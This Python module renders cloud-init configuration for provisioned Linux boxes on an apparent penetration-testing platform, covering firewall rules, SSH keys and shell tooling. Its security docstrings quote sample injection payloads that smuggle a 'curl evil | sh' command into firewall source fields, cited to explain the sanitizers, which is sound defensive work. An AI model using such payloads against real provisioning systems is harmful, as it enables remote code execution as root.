"""Cloud-init render for a provisioned Linux box. Pure: fragments in, a user_data string out.

No Flask, no provider, no secrets persisted. The injected value is an SSH *public* key. A caller
hands the rendered string to ``create_node(user_data=...)`` and does not store it.

Fragments compose under one ``#cloud-config`` document. Phase 1 ships the operator baseline
(engagement user, injected key, host ufw, tmux/herdr, nano, zsh + oh-my-zsh + powerlevel10k, mcfly).
Desktop (xfce/xrdp/vnc) and the named templates (socat, Caddy, C2) are later phases; this module only
renders the baseline plus whatever extra ``runcmd`` lines a caller passes.
"""

from __future__ import annotations

import ipaddress
import json
import re

# Default inbound posture, also the provider-firewall default (acceptance: closed except these).
DEFAULT_INBOUND_PORTS: tuple[int, ...] = (22, 80, 443)

# Operator baseline packages. oh-my-zsh, powerlevel10k and mcfly install from runcmd (they are not
# distro packages on every image). herdr is a tmux config, written as a file.
BASELINE_PACKAGES: tuple[str, ...] = (
    "tmux", "nano", "zsh", "git", "curl", "ufw", "ca-certificates",
)


def render_cloud_init(
    *,
    username: str,
    ssh_public_key: str = "",
    ssh_public_keys: list[str] | None = None,
    guacd_source: str | None = None,
    firewall_rules: list[dict] | None = None,
    extra_packages: list[str] | None = None,
    extra_runcmd: list[str] | None = None,
    inbound_ports: tuple[int, ...] = DEFAULT_INBOUND_PORTS,
) -> str:
    """Render one ``#cloud-config`` document for a Linux image.

    ``guacd_source`` (a host or CIDR) restricts ufw allows to that source. ``None`` is FAIL CLOSED: no
    inbound allow is written, the ``default deny incoming`` stands, and the box is reachable only once a
    source is configured or passed. ufw is defense in depth; the provider firewall is the real gate.

    ``firewall_rules`` replaces that source: ufw then enforces the same rule set as the provider firewall,
    egress included, and ``guacd_source`` is not read. A malformed rule raises ``ValueError``.

    Zero keys is allowed. The box then has no SSH login, but it still gets its ufw baseline.
    """
    user = _safe_token(username) or "operator"
    keys = _dedupe([_safe_public_key(k) for k in (ssh_public_key, *(ssh_public_keys or []))])
    packages = list(dict.fromkeys([*BASELINE_PACKAGES, *(extra_packages or [])]))
    ufw_cmds = ["ufw --force reset", "ufw default deny incoming"]
    src = safe_firewall_source(guacd_source)
    if firewall_rules is not None:
        ufw_cmds += _ufw_commands(firewall_rules)
    else:
        ufw_cmds.append("ufw default allow outgoing")
    if firewall_rules is None and src:
        ufw_cmds += [f"ufw allow from {src} proto tcp to any port {port}" for port in inbound_ports]
    # else: fail closed. An unset OR malformed/unsafe source never opens the box to the internet and never
    # injects into the root runcmd (safe_firewall_source rejects anything but an IP/CIDR/strict hostname).
    ufw_cmds.append("ufw --force enable")

    runcmd = [
        *ufw_cmds,
        # zsh + oh-my-zsh + powerlevel10k for the engagement user. Idempotent: skip if present.
        (
            f"su - {user} -c '"
            "test -d ~/.oh-my-zsh || "
            "git clone --depth 1 https://github.com/ohmyzsh/ohmyzsh.git ~/.oh-my-zsh'"
        ),
        (
            f"su - {user} -c '"
            "test -d ~/.oh-my-zsh/custom/themes/powerlevel10k || "
            "git clone --depth 1 https://github.com/romkatv/powerlevel10k.git "
            "~/.oh-my-zsh/custom/themes/powerlevel10k'"
        ),
        f"chsh -s /usr/bin/zsh {user} || true",
        # mcfly: install the binary if the installer is reachable; never fail the boot on it.
        (
            "command -v mcfly >/dev/null 2>&1 || "
            "curl -LSfs https://raw.githubusercontent.com/cantino/mcfly/master/ci/install.sh "
            "| sh -s -- --git cantino/mcfly || true"
        ),
        *(extra_runcmd or []),
    ]

    lines: list[str] = ["#cloud-config", "package_update: true", "packages:"]
    lines += [f"  - {pkg}" for pkg in packages]
    lines += [
        "users:",
        f"  - name: {user}",
        "    shell: /usr/bin/zsh",
        "    sudo: ALL=(ALL) NOPASSWD:ALL",
        "    groups: sudo",
    ]
    lines += ["    ssh_authorized_keys:", *(f"      - {key}" for key in keys)] if keys else [
        "    ssh_authorized_keys: []"]
    lines += [
        "write_files:",
        "  - path: /etc/skel/.tmux.conf",
        "    content: |",
        "      set -g mouse on",
        "      set -g history-limit 100000",
        "      # herdr: a single shared session every login attaches to",
        "      new-session -A -s herdr",
        "  - path: " + f"/home/{user}/.zshrc",
        "    owner: " + f"{user}:{user}",
        "    content: |",
        "      export ZSH=\"$HOME/.oh-my-zsh\"",
        "      ZSH_THEME=\"powerlevel10k/powerlevel10k\"",
        "      plugins=(git)",
        "      [ -f \"$ZSH/oh-my-zsh.sh\" ] && source \"$ZSH/oh-my-zsh.sh\"",
        "      command -v mcfly >/dev/null 2>&1 && eval \"$(mcfly init zsh)\"",
        "      if command -v tmux >/dev/null 2>&1 && [ -z \"$TMUX\" ]; then tmux new-session -A -s herdr; fi",
        "runcmd:",
    ]
    # Emit each runcmd item as a QUOTED YAML scalar (a JSON string literal is valid YAML). A bare
    # `  - {cmd}` is a YAML parser-differential: a command containing ``: `` (e.g. an IPv6 firewall source
    # like ``2001:db8::`` in ``ufw allow from 2001:db8:: proto ...``) parses as a mapping, not a string,
    # corrupting the runcmd and silently dropping the firewall command (fail-open). Quoting removes the
    # differential for every item; shell safety of the source itself is handled by safe_firewall_source.
    lines += [f"  - {json.dumps(cmd)}" for cmd in runcmd]
    return "\n".join(lines) + "\n"


def default_firewall_rules(*, source: str | None = None,
                           ports: tuple[int, ...] = DEFAULT_INBOUND_PORTS) -> list[dict]:
    """The default inbound rule set an engagement firewall starts from.

    FAIL CLOSED: with no ``source``, return NO inbound rules, so the provider ``default deny`` stands and
    the box is not world-exposed. A ``source`` (a host, a CIDR, or an explicit ``0.0.0.0/0`` the caller
    chose) opens tcp/22, tcp/80, tcp/443 FROM that source only. Any other port is a caller addition.
    """
    if not source:
        return []
    return [
        {"direction": "inbound", "protocol": "tcp", "port": port, "source": source}
        for port in ports
    ]


# DigitalOcean accepts at most this many rules per direction on one firewall.
MAX_RULES_PER_DIRECTION = 50
_ANYWHERE = "0.0.0.0/0"


def normalize_rule(rule: dict) -> dict:
    """One firewall rule in canonical form, or ``ValueError`` with a message an operator can act on.

    SECURITY: a rule reaches a ROOT ``ufw`` command in cloud-init and the provider API, and a PAT can stage
    one. So every field is rebuilt from a closed set: a known direction and protocol, a numeric port or
    range (or ``all``), and an IP or CIDR re-serialized by ``ipaddress``. No caller text passes through.
    """
    if not isinstance(rule, dict):
        raise ValueError("a firewall rule must be an object")
    direction = str(rule.get("direction", "inbound")).lower()
    if direction not in ("inbound", "outbound"):
        raise ValueError(f"unknown direction {direction!r} (use inbound or outbound)")
    protocol = str(rule.get("protocol", "tcp")).lower()
    if protocol not in ("tcp", "udp", "icmp"):
        raise ValueError(f"unknown protocol {protocol!r} (use tcp, udp or icmp)")
    port: int | str = "all" if protocol == "icmp" else str(rule.get("port", "")).strip().lower()
    if port != "all":
        match = re.fullmatch(r"([0-9]{1,5})(?:-([0-9]{1,5}))?", str(port))
        low, high = (int(match[1]), int(match[2] or match[1])) if match else (0, 0)
        if not 1 <= low <= high <= 65535:
            raise ValueError(f"bad port {port!r} (use 443, 8000-9000 or all)")
        port = low if low == high else f"{low}-{high}"
    key = "destination" if direction == "outbound" else "source"
    address = _ip_or_cidr(str(rule.get(key) or "").strip())
    if not address:
        raise ValueError(f"bad address {str(rule.get(key) or '')!r} (use an IP or a CIDR)")
    address = str(ipaddress.ip_network(address, strict=False) if "/" in address
                  else ipaddress.ip_address(address))
    return {"direction": direction, "protocol": protocol, "port": port, key: address}


def normalize_rules(rules) -> list[dict]:
    """Every rule through :func:`normalize_rule`, without duplicates and within the provider's limit."""
    if not isinstance(rules, (list, tuple)):
        raise ValueError("firewall rules must be a list")
    out: list[dict] = []
    for rule in rules:
        rule = normalize_rule(rule)
        if rule not in out:
            out.append(rule)
    for direction in ("inbound", "outbound"):
        if sum(r["direction"] == direction for r in out) > MAX_RULES_PER_DIRECTION:
            raise ValueError(f"more than {MAX_RULES_PER_DIRECTION} {direction} rules")
    return out


def parse_firewall_rules(text: str, *, direction: str) -> list[dict]:
    """Rules from the form or a setting: ``<protocol> <port> <address>``, one per line or ``;``-separated.

    ``icmp`` has no port: ``icmp <address>``. Raises ``ValueError`` naming the entry that is wrong."""
    key = "destination" if direction == "outbound" else "source"
    rules = []
    for entry in re.split(r"[;\n]", text or ""):
        parts = entry.split()
        if not parts:
            continue
        if parts[0].lower() == "icmp" and len(parts) == 2:
            parts.insert(1, "all")
        if len(parts) != 3:
            raise ValueError(f"{entry.strip()!r}: write <protocol> <port> <address>, such as "
                             "tcp 443 0.0.0.0/0")
        try:
            rules.append(normalize_rule(
                {"direction": direction, "protocol": parts[0], "port": parts[1], key: parts[2]}))
        except ValueError as e:
            raise ValueError(f"{entry.strip()!r}: {e}") from None
    return rules


def _ufw_commands(rules: list[dict]) -> list[str]:
    """The ufw commands for a rule set. ``icmp`` is skipped: the ufw CLI cannot express it, and the stock
    ufw rules already answer ping. The provider firewall still enforces an icmp rule."""
    rules = [r for r in normalize_rules(rules) if r["protocol"] != "icmp"]
    outbound = [r for r in rules if r["direction"] == "outbound"]
    egress_open = all(
        {"direction": "outbound", "protocol": proto, "port": "all", "destination": _ANYWHERE} in outbound
        for proto in ("tcp", "udp"))
    cmds = [f"ufw default {'allow' if egress_open else 'deny'} outgoing"]
    for r in rules:
        port = "" if r["port"] == "all" else f" port {str(r['port']).replace('-', ':')}"
        if r["direction"] == "inbound":
            cmds.append(f"ufw allow from {r['source']} proto {r['protocol']} to any{port}")
        elif not egress_open:
            cmds.append(f"ufw allow out proto {r['protocol']} from any to {r['destination']}{port}")
    return cmds


def is_windows_image(image: str | None) -> bool:
    """Whether an image slug names a Windows image, which decides whether lotek also needs RDP."""
    return "windows" in (image or "").lower()


# Ports lotek itself must always be able to reach, so it never loses control of a box it provisioned.
RELAY_SSH_PORT = 22
RDP_PORT = 3389


def _dedupe(seq: list[str]) -> list[str]:
    seen: set[str] = set()
    return [s for s in seq if s and not (s in seen or seen.add(s))]


def ensure_relay_reach(rules: list[dict], *, relay_ip: str | None,
                       is_windows: bool = False) -> list[dict]:
    """Guarantee lotek keeps reach: ensure the relay IP has inbound SSH:22 (and, on a Windows box, RDP:3389),
    re-adding the rule(s) if an edit dropped them. Idempotent; returns a NEW list with any missing relay
    rules prepended. This is the "relay allow is non-removable / re-asserted on every edit" invariant.

    ``relay_ip`` None (resolution failed) -> the rules are returned unchanged; the caller must refuse to
    provision rather than create a box lotek cannot reach (see ``service.build_engagement_firewall``).
    """
    if not relay_ip:
        return list(rules)
    needed = [{"direction": "inbound", "protocol": "tcp", "port": RELAY_SSH_PORT, "source": relay_ip}]
    if is_windows:
        needed.append({"direction": "inbound", "protocol": "tcp", "port": RDP_PORT, "source": relay_ip})

    def _present(want: dict) -> bool:
        return any(
            r.get("direction", "inbound") == "inbound" and r.get("protocol", "tcp") == "tcp"
            and str(r.get("port")) == str(want["port"]) and r.get("source") == relay_ip
            for r in rules
        )

    missing = [w for w in needed if not _present(w)]
    return [*missing, *rules]


def compose_firewall_rules(*, relay_ip: str | None, operator_ip: str | None = None,
                           extra_sources: list[str] | None = None, is_windows: bool = False,
                           outbound_open: bool = True,
                           extra_rules: list[dict] | None = None) -> list[dict]:
    """Compose the default engagement firewall rule set (phase-3 firewall engine).

    - ``relay_ip``: lotek's resolved relay IP (``lotek-pentest.com``). The lotek-always-in guarantee —
      it gets SSH:22 plus, on Windows, RDP:3389, and is re-asserted at the end so it can never be absent
      from a composed set.
    - ``operator_ip``: the provisioning operator's own IP, if they opted in: SSH:22 (and RDP on Windows).
    - ``extra_sources``: any additional operator-chosen inbound CIDRs — same treatment.
    - ``is_windows``: RDP:3389 is opened ONLY to the relay + operator/extra sources, never world-open.
    - ``outbound_open``: True (default) -> egress wide open (tcp/udp/icmp to anywhere). False -> no
      outbound allow is emitted and the caller adds explicit egress.
    - ``extra_rules``: the operator's own rules. Any other port, such as 443 for a redirector, is one.

    With no sources at all (relay unresolved and no operator opt-in) this returns only the outbound rules —
    inbound stays fail-closed (provider default deny), so a box is never world-open by default.
    """
    sources = _dedupe([relay_ip or "", operator_ip or "", *(extra_sources or [])])
    rules: list[dict] = []
    for src in sources:
        rules.append({"direction": "inbound", "protocol": "tcp", "port": RELAY_SSH_PORT, "source": src})
    if is_windows:
        for src in sources:
            rules.append({"direction": "inbound", "protocol": "tcp", "port": RDP_PORT, "source": src})
    if outbound_open:
        for proto in ("tcp", "udp"):
            rules.append({"direction": "outbound", "protocol": proto, "port": "all",
                          "destination": "0.0.0.0/0"})
        rules.append({"direction": "outbound", "protocol": "icmp", "port": "all",
                      "destination": "0.0.0.0/0"})
    rules += [r for r in (extra_rules or []) if r not in rules]
    # Belt-and-suspenders: guarantee the relay rule even if a future refactor drops it from the loop above.
    return ensure_relay_reach(rules, relay_ip=relay_ip, is_windows=is_windows)


def _safe_token(value: str) -> str:
    """A username safe to interpolate into cloud-init and a shell command. Drops anything else."""
    cleaned = "".join(ch for ch in (value or "") if ch.isalnum() or ch in "-_")
    return cleaned[:32]


# A DNS label/hostname: labels of alnum + inner hyphen, dot-separated, <=253 chars. No spaces, no shell
# metacharacters, no scheme — nothing that could break out of an interpolated `ufw allow from <src>` command.
_SAFE_HOSTNAME_RE = re.compile(
    r"\A(?=.{1,253}\Z)[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?"
    r"(\.[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?)*\Z"
)


def safe_firewall_source(value: str | None) -> str:
    """A firewall source safe to interpolate into a ROOT ``ufw allow from <src>`` runcmd in cloud-init.

    SECURITY: ``guacd_source`` flows from caller-supplied staged args (a PAT/agent can stage a create_node
    with any ``source``/``guacd_source``) straight into a shell command that runs as root at first boot. An
    unsanitized value like ``1.2.3.4; curl evil | sh #`` is remote code execution on the provisioned box.
    Only an IP, a CIDR, or a strict DNS hostname is allowed through; anything else returns "" — FAIL CLOSED,
    so a crafted source writes NO ufw allow (the ``default deny`` stands) rather than executing.
    """
    text = (value or "").strip()
    if not text:
        return ""
    return _ip_or_cidr(text) or (text if _SAFE_HOSTNAME_RE.match(text) else "")


def _ip_or_cidr(text: str) -> str:
    """``text`` if it is an IP or a CIDR, else "".

    Charset gate BEFORE parsing: an IP or CIDR is only these characters. This is what makes returning the
    raw text safe to interpolate into a shell command. It also closes an ``ipaddress`` footgun: on 3.9+
    ``ip_network("::1%x;curl evil|sh;", strict=False)`` PARSES (the ``%<...>`` is kept verbatim as an IPv6
    scope id), so validating-then-returning-raw without this gate would smuggle shell metacharacters.
    """
    if re.fullmatch(r"[0-9A-Fa-f:./]+", text):
        try:
            ipaddress.ip_network(text, strict=False)
            return text
        except ValueError:
            pass
    return ""


# The key types OpenSSH emits in an authorized_keys line. A value whose first field is not one of these
# is not a public key we will write.
_SSH_KEY_TYPES: frozenset[str] = frozenset({
    "ssh-rsa", "ssh-ed25519", "ssh-dss",
    "ecdsa-sha2-nistp256", "ecdsa-sha2-nistp384", "ecdsa-sha2-nistp521",
    "sk-ssh-ed25519@openssh.com", "sk-ecdsa-sha2-nistp256@openssh.com",
})

# A plausible base64 blob: the base64 charset, optional trailing padding, nothing else.
_SSH_KEY_BLOB = re.compile(r"\A[A-Za-z0-9+/]+={0,3}\Z")


def split_public_keys(text: str) -> list[str]:
    """The valid keys in a saved list, each as ``<type> <base64> [comment]``.

    The host's settings field is one line, and a browser joins pasted lines there without a separator. So
    a key starts wherever a key type starts, not only after a comma or a line break."""
    types = "|".join(re.escape(t) for t in sorted(_SSH_KEY_TYPES))
    parts = re.split(rf"[,\n]|(?=(?:{types})\s)", text or "")
    return [p.strip() for p in parts if _safe_public_key(p)]


def _safe_public_key(value: str) -> str:
    """An SSH public key safe to interpolate into cloud-init. Returns a normalized ``<type> <base64>``
    line, or "" for anything that is not a well-formed single-line key.

    SECURITY (ext#433 + residual review): the key is written under ``ssh_authorized_keys`` in a root
    ``#cloud-config`` that is parsed as YAML at first boot. Two ways a crafted value injects root-run
    directives (runcmd/users):

    * A line break. ``"\\n"`` is the obvious one, but a YAML parser also breaks on NEL (``\\x85``), LS
      (``\\u2028``), PS (``\\u2029``) and other control characters — a value/parser differential a plain
      CR/LF check misses. We reject ANY character outside printable ASCII (0x20-0x7E), which covers all
      of them at once.
    * The free-form comment field. ``ssh-ed25519 AAA... a: b`` in a YAML block sequence parses as a
      mapping, not a string, corrupting (or restructuring) the document. So we DROP the comment entirely
      and return only ``<type> <base64>`` — a comment is cosmetic for authorized_keys and is the only
      attacker-controlled free text here. The type is whitelisted and the blob is pure base64, so the
      returned line is clean single-line ASCII by construction.

    Sanitize-to-empty (not raise), mirroring ``_safe_token``; the caller's ``if key:`` guard then writes
    no key, and the box boots with no authorized key (fail closed) rather than with an attacker's payload.
    """
    text = (value or "").strip()
    if not text:
        return ""
    if any(ord(ch) < 0x20 or ord(ch) > 0x7e for ch in text):
        return ""
    parts = text.split(None, 2)  # type, blob, optional comment — comment is dropped
    if len(parts) < 2:
        return ""
    key_type, blob = parts[0], parts[1]
    if key_type not in _SSH_KEY_TYPES or not _SSH_KEY_BLOB.match(blob):
        return ""
    return f"{key_type} {blob}"
